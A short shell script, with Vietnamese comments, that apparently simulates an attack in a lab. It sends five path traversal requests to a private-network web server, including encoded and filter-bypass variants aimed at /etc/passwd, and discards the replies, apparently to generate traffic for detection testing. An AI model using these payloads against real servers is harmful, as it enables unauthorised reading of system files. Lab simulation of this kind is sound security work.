#!/bin/sh
# KỊCH BẢN 4 — Path traversal đọc tệp hệ thống (chạy trên mophong-attacker)
W=http://10.66.0.10; SRC=${SRC:-10.66.0.200}
for p in "download?file=report.pdf" "download?file=../report.pdf" "download?file=../../etc/passwd" "download?file=..%2f..%2f..%2fetc%2fpasswd" "download?file=....//....//....//etc/passwd"; do
  curl -s --path-as-is -o /dev/null --interface $SRC -A "Mozilla/5.0" "$W/$p"; sleep 1
done
echo "[+] Đã gửi 5 request path traversal"
